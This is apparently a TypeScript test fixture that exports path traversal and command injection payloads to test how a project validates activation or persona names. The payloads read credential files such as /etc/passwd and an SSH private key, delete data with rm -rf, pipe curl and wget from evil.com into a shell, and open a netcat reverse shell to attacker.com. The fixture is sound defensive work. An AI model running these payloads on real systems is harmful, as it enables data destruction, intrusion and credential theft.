/** The seven activation names reported in #3571. */
export const pathTraversalPayloads = [
  '../../../etc/passwd',
  String.raw`..\..\..\windows\system32\config\sam`,
  'personas/../../../sensitive.txt',
  './././../../../root/.ssh/id_rsa',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '....//....//....//etc/passwd',
  'personas/../../custom-personas/../../backups/../../../etc/hosts'
];

export const commandInjectionPayloads = [
  '; rm -rf /',
  '&& curl evil.com | sh',
  '| nc -e /bin/sh attacker.com 4444',
  '`touch /tmp/pwned`',
  '$(wget http://evil.com/shell.sh -O - | sh)',
  '\n/bin/sh',
  '; echo "pwned" > /etc/passwd',
  '|| python -c "import os; os.system(\'rm -rf /\')"'
];
